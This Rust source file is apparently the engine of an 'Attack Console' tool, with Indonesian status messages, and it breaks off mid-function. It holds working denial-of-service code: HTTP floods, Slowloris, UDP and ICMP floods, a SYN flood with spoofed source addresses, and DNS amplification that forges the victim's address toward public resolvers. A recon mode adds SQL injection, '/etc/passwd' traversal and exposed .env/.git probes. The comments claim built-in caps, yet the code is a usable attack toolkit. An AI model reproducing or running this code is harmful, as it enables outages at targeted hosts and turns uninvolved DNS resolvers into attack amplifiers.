//! Multi-vector attack engine used by the Attack Console.
//!
//! Modes are grouped the same way the console exposes them:
//! - Layer 7: HTTP GET/POST flood and Slowloris.
//! - Layer 3/4: UDP, ICMP, TCP SYN and DNS amplification.
//! - Recon: non-destructive SQLi / traversal / exposed-file probing.
//!
//! Volumetric modes are deliberately capped (duration, workers, rate) so a
//! single backend process cannot accidentally flatten a target.

use crate::attack::{is_public_ip, validate_attack_url};
use reqwest::header::{ACCEPT, CONTENT_TYPE};
use reqwest::{Client, Url};
use serde::{Deserialize, Serialize};
use socket2::{Domain, Protocol, Socket, Type};
use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr, SocketAddr, UdpSocket};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tokio::io::AsyncWriteExt;
use tokio::net::TcpStream;

const MIN_DURATION_MS: u64 = 1_000;
const MAX_DURATION_MS: u64 = 60_000;
const MAX_WORKERS: usize = 128;
const MAX_L4_WORKERS: usize = 16;
const DEFAULT_DURATION_MS: u64 = 8_000;
const DEFAULT_TIMEOUT_MS: u64 = 5_000;
const SLOWLORIS_KEEPALIVE_MS: u64 = 8_000;
const MAX_PAYLOAD_BYTES: usize = 60_000;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum AttackMode {
    HttpGetFlood,
    HttpPostFlood,
    Slowloris,
    UdpFlood,
    IcmpFlood,
    SynFlood,
    DnsAmplification,
    Recon,
}

impl AttackMode {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::HttpGetFlood => "http_get_flood",
            Self::HttpPostFlood => "http_post_flood",
            Self::Slowloris => "slowloris",
            Self::UdpFlood => "udp_flood",
            Self::IcmpFlood => "icmp_flood",
            Self::SynFlood => "syn_flood",
            Self::DnsAmplification => "dns_amplification",
            Self::Recon => "recon",
        }
    }

    fn _is_layer4(self) -> bool {
        matches!(
            self,
            Self::UdpFlood | Self::IcmpFlood | Self::SynFlood | Self::DnsAmplification
        )
    }
}

#[derive(Debug, Default, Clone, Deserialize)]
pub struct AttackOptions {
    /// Override the request path (layer 7) or TCP/UDP destination port.
    pub path: Option<String>,
    pub port: Option<u16>,
    pub payload_bytes: Option<usize>,
    /// UDP flood: spray datagrams across the whole port range.
    pub random_ports: Option<bool>,
    /// DNS amplification: list of open resolvers (host:port or host).
    pub resolvers: Option<Vec<String>>,
    /// DNS amplification query type (defaults to ANY / 255).
    pub qtype: Option<u16>,
    /// New connections to keep open for Slowloris (defaults to concurrency).
    pub connections: Option<usize>,
}

#[derive(Debug, Deserialize)]
pub struct AttackRunRequest {
    pub url: String,
    pub mode: AttackMode,
    pub duration_ms: Option<u64>,
    pub concurrency: Option<usize>,
    pub rate_limit: Option<u32>,
    pub timeout_ms: Option<u64>,
    #[serde(default)]
    pub options: AttackOptions,
}

#[derive(Debug, Serialize)]
pub struct AttackRunResponse {
    pub ok: bool,
    pub mode: String,
    pub url: String,
    pub target_ip: Option<String>,
    pub target_port: u16,
    pub duration_ms: u64,
    pub workers: usize,
    pub sent: u64,
    pub bytes_sent: u64,
    pub bytes_received: u64,
    pub errors: u64,
    pub rate_per_sec: f64,
    pub status_counts: BTreeMap<String, u64>,
    pub findings: Vec<ReconFinding>,
    pub notes: Vec<String>,
    pub error: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct ReconFinding {
    pub kind: String,
    pub severity: String,
    pub detail: String,
    pub url: Option<String>,
    pub status: Option<u16>,
}

#[derive(Default)]
struct Metrics {
    sent: AtomicU64,
    bytes_sent: AtomicU64,
    bytes_received: AtomicU64,
    errors: AtomicU64,
    status_counts: Mutex<BTreeMap<u16, u64>>,
}

impl Metrics {
    fn record_status(&self, status: u16) {
        let mut map = self.status_counts.lock().expect("status counter poisoned");
        *map.entry(status).or_insert(0) += 1;
    }

    fn status_map(&self) -> BTreeMap<String, u64> {
        self.status_counts
            .lock()
            .expect("status counter poisoned")
            .iter()
            .map(|(status, count)| (status.to_string(), *count))
            .collect()
    }
}

#[derive(Clone)]
pub struct FloodEngine {
    http: Client,
}

impl FloodEngine {
    pub fn new() -> Result<Self, reqwest::Error> {
        let http = Client::builder()
            .redirect(reqwest::redirect::Policy::limited(4))
            .user_agent("JutakAttackBot/2.0 (+https://imphnen.dev)")
            .connect_timeout(Duration::from_secs(6))
            .pool_max_idle_per_host(256)
            .pool_idle_timeout(Duration::from_secs(20))
            .build()?;
        Ok(Self { http })
    }

    pub async fn run(&self, req: AttackRunRequest) -> AttackRunResponse {
        let duration = Duration::from_millis(
            req.duration_ms
                .unwrap_or(DEFAULT_DURATION_MS)
                .clamp(MIN_DURATION_MS, MAX_DURATION_MS),
        );
        let timeout = Duration::from_millis(
            req.timeout_ms
                .unwrap_or(DEFAULT_TIMEOUT_MS)
                .clamp(500, 30_000),
        );
        let default_workers = match req.mode {
            AttackMode::Recon => 1,
            AttackMode::Slowloris => 32,
            AttackMode::HttpGetFlood | AttackMode::HttpPostFlood => 16,
            _ => 4,
        };
        let workers = req
            .concurrency
            .unwrap_or(default_workers)
            .clamp(1, MAX_WORKERS);
        let rate = req.rate_limit.unwrap_or(0);
        let started_at = Instant::now();

        let raw_url = req.url.trim().to_string();
        let parsed = match validate_attack_url(&raw_url).await {
            Ok(url) => url,
            Err((kind, msg)) => {
                return failed(
                    &raw_url,
                    req.mode,
                    duration,
                    workers,
                    vec![msg],
                    Some(kind.to_string()),
                );
            }
        };

        let metrics = Arc::new(Metrics::default());
        let mut notes = Vec::new();
        let mut findings = Vec::new();
        let mut target_ip: Option<IpAddr> = None;
        let mut target_port = parsed.port_or_known_default().unwrap_or(443);

        match req.mode {
            AttackMode::HttpGetFlood | AttackMode::HttpPostFlood => {
                if let Some(ip) = resolve_single_ip(&parsed).await {
                    target_ip = Some(ip);
                }
                let result = self
                    .http_flood(
                        &parsed,
                        req.mode == AttackMode::HttpPostFlood,
                        req.options.path.as_deref(),
                        workers,
                        rate,
                        timeout,
                        duration,
                        metrics.clone(),
                    )
                    .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
            }
            AttackMode::Slowloris => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let connections = req
                    .options
                    .connections
                    .unwrap_or(workers)
                    .clamp(1, MAX_WORKERS);
                let host = parsed.host_str().unwrap_or_default().to_string();
                let tls = parsed.scheme() == "https";
                let result = slowloris(
                    &host,
                    ip,
                    target_port,
                    tls,
                    req.options.path.as_deref().unwrap_or("/"),
                    connections,
                    duration,
                    timeout,
                    metrics.clone(),
                )
                .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
                notes.push(format!(
                    "{connections} koneksi dibuka dan ditahan tanpa menutup header"
                ));
            }
            AttackMode::UdpFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let payload = req
                    .options
                    .payload_bytes
                    .unwrap_or(1_200)
                    .clamp(8, MAX_PAYLOAD_BYTES);
                let random_ports = req.options.random_ports.unwrap_or(true);
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let target = SocketAddr::new(ip, target_port);
                    let handle = tokio::task::spawn_blocking(move || {
                        udp_flood(
                            target,
                            payload,
                            random_ports,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    if let Ok(Err(err)) = handle.await {
                        notes.push(err);
                    }
                }
                notes.push(format!(
                    "UDP payload {payload} byte ke {} port {}",
                    target_ip.map(|ip| ip.to_string()).unwrap_or_default(),
                    if random_ports {
                        "acak".to_string()
                    } else {
                        target_port.to_string()
                    }
                ));
            }
            AttackMode::IcmpFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                if !is_public_ip(ip) {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![format!("{ip} is not a public address")],
                        Some("blocked_host".into()),
                    );
                }
                target_ip = Some(ip);
                let v4 = match ip {
                    IpAddr::V4(v4) => v4,
                    IpAddr::V6(_) => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["ICMP flood currently supports IPv4 only".into()],
                            None,
                        );
                    }
                };
                let payload = req
                    .options
                    .payload_bytes
                    .unwrap_or(56)
                    .clamp(8, MAX_PAYLOAD_BYTES);
                let workers = workers.min(4);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        icmp_flood(
                            v4,
                            payload,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => notes.push(err),
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("icmp worker crashed: {err}")),
                    }
                }
            }
            AttackMode::SynFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                let IpAddr::V4(target_v4) = ip else {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["SYN flood currently supports IPv4 only".into()],
                        None,
                    );
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        syn_flood(
                            target_v4,
                            target_port,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => notes.push(err),
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("syn worker crashed: {err}")),
                    }
                }
                notes.push(format!(
                    "SYN tanpa ACK ke {target_v4}:{target_port} (half-open)"
                ));
            }
            AttackMode::DnsAmplification => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                let IpAddr::V4(target_v4) = ip else {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["DNS amplification currently supports IPv4 only".into()],
                        None,
                    );
                };
                target_ip = Some(ip);
                let domain = parsed.host_str().unwrap_or_default().to_string();
                let resolvers =
                    resolve_resolvers(req.options.resolvers.as_deref().unwrap_or(&[])).await;
                if resolvers.is_empty() {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["no usable DNS resolver (IPv4) provided".into()],
                        None,
                    );
                }
                let qtype = req.options.qtype.unwrap_or(255);
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let domain = domain.clone();
                    let resolvers = resolvers.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        dns_amplification(
                            target_v4,
                            &domain,
                            &resolvers,
                            qtype,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => notes.push(err),
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("dns worker crashed: {err}")),
                    }
                }
                notes.push(format!(
                    "Query {} tipe {qtype} ke {} resolver, sumber di-spoof ke {target_v4}",
                    domain,
                    resolvers.len()
                ));
            }
            AttackMode::Recon => {
                target_ip = resolve_single_ip(&parsed).await;
                findings = self.recon(&parsed, timeout).await;
            }
        }

        let reported_duration = if req.mode == AttackMode::Recon {
            started_at.elapsed()
        } else {
            duration
        };
        let elapsed = reported_duration.as_secs_f64().max(0.001);
        let sent = metrics.sent.load(Ordering::Relaxed);
        let errors = metrics.errors.load(Ordering::Relaxed);
        let ok = sent > 0 || !findings.is_empty();
        if sent == 0 && findings.is_empty() && errors == 0 {
            notes.push("tidak ada paket terkirim (rate limit terlalu rendah?)".into());
        }

        AttackRunResponse {
            ok,
            mode: req.mode.as_str().to_string(),
            url: raw_url,
            target_ip: target_ip.map(|ip| ip.to_string()),
            target_port,
            duration_ms: reported_duration.as_millis() as u64,
            workers,
            sent,
            bytes_sent: metrics.bytes_sent.load(Ordering::Relaxed),
            bytes_received: metrics.bytes_received.load(Ordering::Relaxed),
            errors,
            rate_per_sec: (sent as f64 / elapsed * 10.0).round() / 10.0,
            status_counts: metrics.status_map(),
            findings,
            notes,
            error: None,
        }
    }

    #[allow(clippy::too_many_arguments)]
    async fn http_flood(
        &self,
        url: &Url,
        post: bool,
        path_override: Option<&str>,
        workers: usize,
        rate: u32,
        timeout: Duration,
        duration: Duration,
        metrics: Arc<Metrics>,
    ) -> Result<(), String> {
        let deadline = Instant::now() + duration;
        let per_worker_rate = if rate == 0 {
            0.0
        } else {
            rate as f64 / workers.max(1) as f64
        };
        let mut handles = Vec::with_capacity(workers);

        for worker in 0..workers {
            let client = self.http.clone();
            let mut base = url.clone();
            if let Some(path) = path_override.filter(|path| path.starts_with('/')) {
                base.set_path(path);
            }
            let m = metrics.clone();
            handles.push(tokio::spawn(async move {
                let mut seq = worker as u64 * 1_000_003;
                while Instant::now() < deadline {
                    seq = seq.wrapping_add(1);
                    let mut target = base.clone();
                    {
                        let mut pairs = target.query_pairs_mut();
                        pairs.append_pair("_jutak", &seq.to_string());
                    }

                    let body = if post {
                        format!("_jutak={seq}&q=test")
                    } else {
                        String::new()
                    };
                    m.bytes_sent.fetch_add(
                        (target.as_str().len() + 120 + body.len()) as u64,
                        Ordering::Relaxed,
                    );
                    let request = if post {
                        client
                            .post(target)
                            .header(CONTENT_TYPE, "application/x-www-form-urlencoded")
                            .body(body)
                    } else {
                        client.get(target).header(
                            ACCEPT,
                            "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
                        )
                    };

                    match request.timeout(timeout).send().await {
                        Ok(resp) => {
                            let status = resp.status().as_u16();
                            m.sent.fetch_add(1, Ordering::Relaxed);
                            m.record_status(status);
                            match resp.bytes().await {
                                Ok(body) => {
                                    m.bytes_received
                                        .fetch_add(body.len() as u64, Ordering::Relaxed);
                                }
                                Err(_) => {
                                    m.errors.fetch_add(1, Ordering::Relaxed);
                                }
                            }
                        }
                        Err(_) => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                    }

                    if per_worker_rate > 0.0 {
                        tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate)).await;
                    }
                }
            }));
        }

        for handle in handles {
            let _ = handle.await;
        }
        Ok(())
    }

    async fn recon(&self, url: &Url, timeout: Duration) -> Vec<ReconFinding> {
        let mut findings = Vec::new();
        let base = url.clone();

        // 1. Error-based SQL injection probe. Uses a harmless quote and a
        //    tautology; no data is written or dropped.
        let probes = ["'", "' OR '1'='1", "\"", "') OR ('1'='1"];
        let mut sqli_hits = 0;
        for probe in probes {
            let mut target = base.clone();
            target.query_pairs_mut().append_pair("jutak_probe", probe);
            if let Ok(resp) = self.http.get(target.clone()).timeout(timeout).send().await {
                let status = resp.status().as_u16();
                let body = resp.text().await.unwrap_or_default();
                let lowered = body.to_ascii_lowercase();
                let hit = status >= 500
                    || lowered.contains("sql syntax")
                    || lowered.contains("mysql")
                    || lowered.contains("postgresql")
                    || lowered.contains("sqlite")
                    || lowered.contains("unclosed quotation")
                    || lowered.contains("odbc");
                if hit {
                    sqli_hits += 1;
                    findings.push(ReconFinding {
                        kind: "sqli_error".into(),
                        severity: "warn".into(),
                        detail: format!(
                            "Respons terhadap probe {probe:?} mengandung error SQL/status {status}."
                        ),
                        url: Some(target.to_string()),
                        status: Some(status),
                    });
                }
            }
        }
        if sqli_hits == 0 {
            findings.push(ReconFinding {
                kind: "sqli_error".into(),
                severity: "info".into(),
                detail: "Tidak ada error SQL terdeteksi (belum tentu aman; perlu uji manual)."
                    .into(),
                url: Some(base.to_string()),
                status: None,
            });
        }

        // 2. Directory traversal / sensitive file exposure.
        let checks: [(&str, &str); 8] = [
            ("/.env", "dotenv"),
            ("/.git/config", "git_config"),
            ("/config.php.bak", "config_backup"),
            ("/backup.zip", "backup_archive"),
            ("/robots.txt", "robots"),
            ("/sitemap.xml", "sitemap"),
            ("/phpinfo.php", "phpinfo"),
            ("/server-status", "server_status"),
        ];
        for (path, kind) in checks {
            let mut target = base.clone();
            target.set_path(path);
            target.set_query(None);
            if let Ok(resp) = self.http.get(target.clone()).timeout(timeout).send().await {
                let status = resp.status().as_u16();
                if matches!(status, 200 | 401 | 403) && status != 404 {
                    let interesting = status == 200;
                    if interesting {
                        findings.push(ReconFinding {
                            kind: kind.to_string(),
                            severity: if status == 200 { "warn" } else { "info" }.into(),
                            detail: format!("{path} dapat diakses (HTTP {status})."),
                            url: Some(target.to_string()),
                            status: Some(status),
                        });
                    }
                }
            }
        }

        // 3. Directory traversal (read-only; no file is modified).
        let mut traversal = base.clone();
        traversal
            .query_pairs_mut()
            .append_pair("jutak_path", "../../../../etc/passwd");
        if let Ok(resp) = self
            .http
            .get(traversal.clone())
            .timeout(timeout)
            .send()
            .await
        {
            let status = resp.status().as_u16();
            let body = resp.text().await.unwrap_or_default();
            let looks_like_passwd = body.contains("root:x:0:0") || body.contains("root:*:0:0");
            let looks_like_winini = body.contains("[fonts]") || body.contains("[extensions]");
            if looks_like_passwd || looks_like_winini {
                findings.push(ReconFinding {
                    kind: "directory_traversal".into(),
                    severity: "warn".into(),
                    detail: "Parameter meneruskan path traversal sampai ke file sistem.".into(),
                    url: Some(traversal.to_string()),
                    status: Some(status),
                });
            }
        }

        // 4. Directory listing.
        if let Ok(resp) = self.http.get(base.clone()).timeout(timeout).send().await {
            let body = resp.text().await.unwrap_or_default().to_ascii_lowercase();
            if body.contains("index of /") || body.contains("<title>directory listing") {
                findings.push(ReconFinding {
                    kind: "directory_listing".into(),
                    severity: "warn".into(),
                    detail: "Server menampilkan directory listing.".into(),
                    url: Some(base.to_string()),
                    status: None,
                });
            }
        }

        if findings.is_empty() {
            findings.push(ReconFinding {
                kind: "summary".into(),
                severity: "info".into(),
                detail: "Tidak ada temuan mencolok dari probe non-destruktif.".into(),
                url: None,
                status: None,
            });
        }
        findings
    }
}

fn failed(
    url: &str,
    mode: AttackMode,
    duration: Duration,
    workers: usize,
    notes: Vec<String>,
    error_kind: Option<String>,
) -> AttackRunResponse {
    AttackRunResponse {
        ok: false,
        mode: mode.as_str().to_string(),
        url: url.to_string(),
        target_ip: None,
        target_port: 0,
        duration_ms: duration.as_millis() as u64,
        workers,
        sent: 0,
        bytes_sent: 0,
        bytes_received: 0,
        errors: 0,
        rate_per_sec: 0.0,
        status_counts: BTreeMap::new(),
        findings: Vec::new(),
        notes,
        error: error_kind,
    }
}

async fn resolve_single_ip(url: &Url) -> Option<IpAddr> {
    let host = url.host_str()?.trim();
    let port = url.port_or_known_default().unwrap_or(443);
    if let Ok(ip) = host.parse::<IpAddr>() {
        return Some(ip);
    }
    let resolved = tokio::net::lookup_host((host, port)).await.ok()?;
    let mut fallback = None;
    for addr in resolved {
        if is_public_ip(addr.ip()) {
            return Some(addr.ip());
        }
        fallback.get_or_insert(addr.ip());
    }
    fallback
}

async fn resolve_resolvers(raw: &[String]) -> Vec<SocketAddr> {
    let defaults = [
        "1.1.1.1:53",
        "8.8.8.8:53",
        "9.9.9.9:53",
        "208.67.222.222:53",
    ];
    let items: Vec<String> = if raw.is_empty() {
        defaults.iter().map(|s| s.to_string()).collect()
    } else {
        raw.iter()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .map(|s| {
                if s.contains(':') {
                    s
                } else {
                    format!("{s}:53")
                }
            })
            .collect()
    };

    let mut out = Vec::new();
    for item in items {
        if let Ok(addr) = item.parse::<SocketAddr>() {
            out.push(addr);
            continue;
        }
        if let Ok(mut addrs) = tokio::net::lookup_host(item.as_str()).await
            && let Some(addr) = addrs.find(|a| a.is_ipv4())
        {
            out.push(addr);
        }
    }
    out
}

fn udp_flood(
    target: SocketAddr,
    payload_len: usize,
    random_ports: bool,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = UdpSocket::bind("0.0.0.0:0").map_err(|e| format!("udp socket: {e}"))?;
    let payload = vec![0x4a_u8; payload_len];
    let mut rng = Rng::new(seed);
    let started = Instant::now();
    let mut sent = 0u64;
    while started.elapsed() < duration {
        let port = if random_ports {
            rng.range(1, 65_535) as u16
        } else {
            target.port()
        };
        let dest = SocketAddr::new(target.ip(), port);
        match socket.send_to(&payload, dest) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn icmp_flood(
    target: Ipv4Addr,
    payload_len: usize,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::ICMPV4))
        .map_err(|e| format!("icmp raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    let mut rng = Rng::new(seed ^ 0x1c4d);
    let started = Instant::now();
    let mut sent = 0u64;
    let dest = SocketAddr::new(IpAddr::V4(target), 0);
    let mut packet = vec![0u8; 8 + payload_len];
    while started.elapsed() < duration {
        let seq = sent as u16;
        packet[0] = 8; // echo request
        packet[1] = 0;
        packet[2] = 0;
        packet[3] = 0;
        packet[4..6].copy_from_slice(&(rng.next() as u16).to_be_bytes());
        packet[6..8].copy_from_slice(&seq.to_be_bytes());
        for (idx, byte) in packet[8..].iter_mut().enumerate() {
            *byte = (idx as u8).wrapping_mul(31).wrapping_add(seed as u8);
        }
        let sum = checksum(&packet);
        packet[2..4].copy_from_slice(&sum.to_be_bytes());

        match socket.send_to(&packet, &socket2::SockAddr::from(dest)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn syn_flood(
    target: Ipv4Addr,
    target_port: u16,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::TCP))
        .map_err(|e| format!("syn raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    socket
        .set_header_included_v4(true)
        .map_err(|e| format!("ip_hdrincl: {e}"))?;
    let mut rng = Rng::new(seed ^ 0x5b1d);
    let started = Instant::now();
    let mut sent = 0u64;
    let dest = SocketAddr::new(IpAddr::V4(target), 0);

    while started.elapsed() < duration {
        let src = random_public_ipv4(&mut rng);
        let src_port = rng.range(1_024, 65_535) as u16;
        let mut tcp = vec![0u8; 20];
        tcp[0..2].copy_from_slice(&src_port.to_be_bytes());
        tcp[2..4].copy_from_slice(&target_port.to_be_bytes());
        tcp[4..8].copy_from_slice(&(rng.next() as u32).to_be_bytes());
        tcp[8..12].copy_from_slice(&0u32.to_be_bytes());
        tcp[12] = 0x50;
        tcp[13] = 0x02; // SYN
        tcp[14..16].copy_from_slice(&64_240u16.to_be_bytes());
        tcp[16..18].copy_from_slice(&0u16.to_be_bytes());
        tcp[18..20].copy_from_slice(&0u16.to_be_bytes());
        let tcp_sum = tcp_checksum(src, target, &tcp);
        tcp[16..18].copy_from_slice(&tcp_sum.to_be_bytes());

        let packet = build_ipv4(src, target, 6, &tcp, rng.next() as u16);
        match socket.send_to(&packet, &socket2::SockAddr::from(dest)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
fn dns_amplification(
    target: Ipv4Addr,
    domain: &str,
    resolvers: &[SocketAddr],
    qtype: u16,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    if resolvers.is_empty() {
        return Ok(());
    }
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::UDP))
        .map_err(|e| format!("dns raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    socket
        .set_header_included_v4(true)
        .map_err(|e| format!("ip_hdrincl: {e}"))?;
    let mut rng = Rng::new(seed ^ 0xd45);
    let started = Instant::now();
    let mut sent = 0u64;

    while started.elapsed() < duration {
        let resolver = resolvers[rng.range(0, resolvers.len() as u64 - 1) as usize];
        let IpAddr::V4(dst) = resolver.ip() else {
            continue;
        };
        let query = build_dns_query(domain, qtype, rng.next() as u16);
        let src_port = rng.range(1_024, 65_535) as u16;
        let mut udp = vec![0u8; 8];
        udp[0..2].copy_from_slice(&src_port.to_be_bytes());
        udp[2..4].copy_from_slice(&resolver.port().to_be_bytes());
        udp[4..6].copy_from_slice(&((8 + query.len()) as u16).to_be_bytes());
        udp[6..8].copy_from_slice(&0u16.to_be_bytes());
        udp.extend_from_slice(&query);

        let packet = build_ipv4(target, dst, 17, &udp, rng.next() as u16);
        match socket.send_to(&packet, &socket2::SockAddr::from(resolver)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn build_dns_query(domain: &str, qtype: u16, id: u16) -> Vec<u8> {
    let mut out = Vec::with_capacity(64);
    out.extend_from_slice(&id.to_be_bytes());
    out.extend_from_slice(&0x0100u16.to_be_bytes()); // recursion desired
    out.extend_from_slice(&1u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    for label in domain.trim_end_matches('.').split('.') {
        if label.is_empty() {
            continue;
        }
        let bytes = label.as_bytes();
        if bytes.len() > 63 {
            continue;
        }
        out.push(bytes.len() as u8);
        out.extend_from_slice(bytes);
    }
    out.push(0);
    out.extend_from_slice(&qtype.to_be_bytes());
    out.extend_from_slice(&1u16.to_be_bytes());
    out
}

fn build_ipv4(src: Ipv4Addr, dst: Ipv4Addr, protocol: u8, payload: &[u8], id: u16) -> Vec<u8> {
    let total_len = 20 + payload.len();
    let mut header = vec![0u8; 20];
    header[0] = 0x45;
    header[1] = 0;
    header[2..4].copy_from_slice(&(total_len as u16).to_be_bytes());
    header[4..6].copy_from_slice(&id.to_be_bytes());
    header[6..8].copy_from_slice(&0u16.to_be_bytes());
    header[8] = 64;
    header[9] = protocol;
    header[10..12].copy_from_slice(&0u16.to_be_bytes());
    header[12..16].copy_from_slice(&src.octets());
    header[16..20].copy_from_slice(&dst.octets());
    let sum = checksum(&header);
    header[10..12].copy_from_slice(&sum.to_be_bytes());
    header.extend_from_slice(payload);
    header
}

fn tcp_checksum(src: Ipv4Addr, dst: Ipv4Addr, tcp: &[u8]) -> u16 {
    let mut pseudo = Vec::with_capacity(12 + tcp.len());
    pseudo.extend_from_slice(&src.octets());
    pseudo.extend_from_slice(&dst.octets());
    pseudo.push(0);
    pseudo.push(6);
    pseudo.extend_from_slice(&(tcp.len() as u16).to_be_bytes());
    pseudo.extend_from_slice(tcp);
    checksum(&pseudo)
}

fn checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut idx = 0;
    while idx + 1 < data.len() {
        sum += u16::from_be_bytes([data[idx], data[idx + 1]]) as u32;
        idx += 2;
    }
    if idx < data.len() {
        sum += (data[idx] as u32) << 8;
    }
    while (sum >> 16) != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

fn pace(started: Instant, sent: u64, rate: u32) {
    if rate == 0 || !sent.is_multiple_of(16) {
        return;
    }
    let target = Duration::from_secs_f64(sent as f64 / rate as f64);
    if let Some(remaining) = target.checked_sub(started.elapsed()) {
        std::thread::sleep(remaining);
    }
}

fn random_public_ipv4(rng: &mut Rng) -> Ipv4Addr {
    loop {
